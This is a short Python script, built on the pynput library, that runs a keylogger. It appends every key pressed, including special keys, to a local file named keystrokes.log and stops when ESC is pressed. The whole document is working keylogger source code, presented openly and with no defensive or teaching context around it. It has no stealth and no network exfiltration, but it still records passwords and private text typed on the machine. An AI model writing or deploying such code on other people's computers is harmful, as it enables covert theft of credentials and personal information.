from pynput import keyboard

log_file = "keystrokes.log"
stop_key = keyboard.Key.esc  # Press ESC to stop logging

def on_press(key):
    with open(log_file, "a") as f:
        try:
            f.write(f"{key.char}")
        except AttributeError:
            f.write(f"[{key.name}]")

    # Stop listener if stop key is pressed
    if key == stop_key:
        print("\n[+] ESC pressed — Stopping keylogger.")
        return False

if __name__ == "__main__":
    print("[*] Keylogger started. Press ESC to stop.\n")
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
